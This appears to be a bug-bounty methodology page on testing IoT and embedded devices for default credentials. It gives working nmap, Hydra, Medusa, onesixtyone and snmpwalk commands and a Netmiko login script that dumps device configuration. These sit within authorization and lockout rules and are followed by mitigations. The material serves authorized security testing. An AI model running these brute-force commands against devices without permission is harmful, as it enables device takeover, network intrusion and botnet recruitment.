# IoT & Embedded Device Default Credential Testing

**Category:** IoT / Embedded Device Testing
**Sub-Category (if any):** Credential Security
**Created on:** 2026-07-06
**Author:** Autonomous Bug-Bounty Agent

---

## 1. Scope & Prerequisites
- Target must be in-scope according to the program's scope file.
- Required permissions: Explicit authorization for credential-based testing; documented rate limits and lockout policies must be agreed upon before testing.
- Legal note: [Reference to internal rule]^[Rule-3.2]

## 2. Overview
IoT and embedded devices frequently ship with hardcoded default credentials (admin/admin, root/root, support/support) that users never change, exposing administrative interfaces via web, SSH, telnet, SNMP, or proprietary protocols. This technique leverages comprehensive default credential databases (CIRT.net, default-password.info, routerpasswords.com, SecLists) combined with automated brute-force tools (Hydra, Medusa) to identify devices still using factory defaults. Discovery often leads to full device compromise, network pivoting, botnet recruitment, and data exfiltration. Critical: rate limiting, account lockout, and authorization boundaries must be respected — this is a precision test, not a reckless spray.

## 3. Required Tools & Versions
| Tool | Minimum Version | Install Command | Official Source |
|------|----------------|----------------|-----------------|
| hydra | v9.6 | `apt install hydra` | [Link][^hydra-source] |
| medusa | v2.2 | `apt install medusa` | [Link][^medusa-source] |
| nmap | v7.94 | `apt install nmap` | [Link][^nmap-source] |
| curl | v8.0 | `apt install curl` | [Repo][^curl-repo] |
| python3-netmiko | v4.2 | `pipx install netmiko` | [Link][^netmiko-source] |

## 4. Step-by-Step Procedure

### 4.1 Service Discovery
```bash
# Discover web interfaces, SSH, telnet, SNMP
nmap -sV -p 80,443,22,23,161,8080,8443 --open -T4 -oA device_scan <target_range>
```

### 4.2 Gather Default Credential Lists
```bash
# Clone SecLists
git clone https://github.com/danielmiessler/SecLists.git

# IoT-specific passwords
cat SecLists/Passwords/Default-Credentials/default-passwords.txt

# Or use curated vendor-specific lists:
# CIRT.net: https://cirt.net/passwords
# default-password.info: web search per vendor
```

> **Tip:** Focus on the device vendor and model. Generic lists are less effective than targeted vendor-password pairs.

### 4.3 Web Interface Default Credential Test
```bash
# Using curl with basic auth
curl -u "admin:admin" -s -o /dev/null -w "%{http_code}" http://<target>/login

# Using hydra for form-based auth
hydra -C <user_pass_list> <target> http-post-form \
  "/login:user=^USER^&pass=^PASS^:F=incorrect"
```

### 4.4 SSH Default Credential Test (Hydra)
```bash
hydra -C <user_pass_list> -t 4 -V ssh://<target>
```

### 4.5 Telnet Default Credential Test (Medusa)
```bash
medusa -H <target> -U <user_list> -P <pass_list> -M telnet -t 3
```

### 4.6 SNMP Default Community String Test
```bash
# Hydra-style with onesixtyone
onesixtyone -c community_strings.txt <target>

# Detail with snmpwalk
snmpwalk -v 2c -c public <target> 1.3.6.1.2.1.1
snmpwalk -v 2c -c private <target> 1.3.6.1.2.1.1
```

### 4.7 Programmatic Testing with Python + Netmiko
```python
from netmiko import ConnectHandler
import json

device = {
    "device_type": "cisco_ios",
    "host": "<target>",
    "username": "admin",
    "password": "admin",
}

try:
    connection = ConnectHandler(**device)
    output = connection.send_command("show running-config")
    print(json.dumps({"success": True, "output_preview": output[:500]}))
    connection.disconnect()
except Exception as e:
    print(json.dumps({"success": False, "error": str(e)}))
```

### 4.8 Rate Limiting & Lockout Awareness
```bash
# Always probe lockout first:
curl -u "admin:wrong1" -s http://<target>/login
curl -u "admin:wrong2" -s http://<target>/login  
curl -u "admin:wrong3" -s http://<target>/login
# If 403/429/lockout occurs after N attempts, do not use automated tools.
```

> **Tip:** Never exceed 3-5 attempts per target without lockout-probing first. Use `-t 1` (single thread) or `-t 2` for Hydra/Medusa to avoid triggering rate limits.

## 5. Verification & Validation
- **Default credential confirmed:** Successful login provides authenticated access (dashboard, shell, config read).
- **Lockout policy identified:** Account locked after N failed attempts; document and cease testing that vector.
- **True positive criteria:** Factory-default credentials work without prior user modification. Cross-reference with device model/firmware version.

Sample Hydra success output:
```
[22][ssh] host: 192.168.1.100   login: admin   password: admin
[80][http-form] host: 192.168.1.100   login: root   password: 1234
```

## 6. Impact Assessment
- **CWE-798:** Use of Hard-coded Credentials (CWE-798)
- **CWE-521:** Weak Password Requirements (CWE-521)
- **CVSS v3.1:** 9.8 (AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H) — Critical. No authentication required for full device compromise.
- **Real-world consequences:** Complete device takeover; lateral movement into corporate/internal networks; IoT botnet recruitment (Mirai-style); data exfiltration; persistent backdoor installation.

## 7. Mitigation & Defense Recommendations
- **Short-term:** Force password change on first login; disable SSH/telnet default accounts; implement IP-based rate limiting.
- **Long-term:** Remove hardcoded credentials entirely; use certificate-based or OAuth device enrollment; enforce password complexity policies; deploy automatic firmware updates that rotate factory defaults; conduct regular IoT credential audits.

## 8. Rule Mapping
| Internal Rule ID | Description |
|------------------|-------------|
| Rule-3.2 | No brute-force without permission — Rate limits, lockout policies, and scope boundaries must be respected. |
| Rule-15 | Credential attack pipeline — Credential discovery must follow the authorized pipeline: default check → known-password spray → targeted user enumeration → research context. |

## 9. References
[^1]: CIRT.net — "Default Passwords Database." https://cirt.net/passwords. Accessed 2026-07-06.
[^2]: SecLists — "Default credentials and password lists." GitHub. https://github.com/danielmiessler/SecLists. Accessed 2026-07-06.
[^3]: Hydra — "Hydra: Network logon cracker." GitHub. https://github.com/vanhauser-thc/thc-hydra. Accessed 2026-07-06.
[^4]: Mirai Botnet Source Code — "CVE-2016-10372 and related IoT default credential exploitation." https://github.com/jgamblin/Mirai-Source-Code. Accessed 2026-07-06.
[^5]: OWASP — "IoT Testing Guide: Testing for Default or Guessable Credentials." https://owasp.org/www-project-iot-security-testing-guide/. Accessed 2026-07-06.
[^hydra-source]: https://github.com/vanhauser-thc/thc-hydra
[^nmap-source]: https://nmap.org/
[^curl-repo]: https://github.com/curl/curl
[^netmiko-source]: https://github.com/ktbyers/netmiko
[^Rule-3.2]: Rule-3.2: No brute-force testing without explicit program permission; always verify lockout policies first.
[^Rule-15]: Rule-15: Credential attacks follow a defined pipeline: default credentials → known password spray → targeted enumeration.
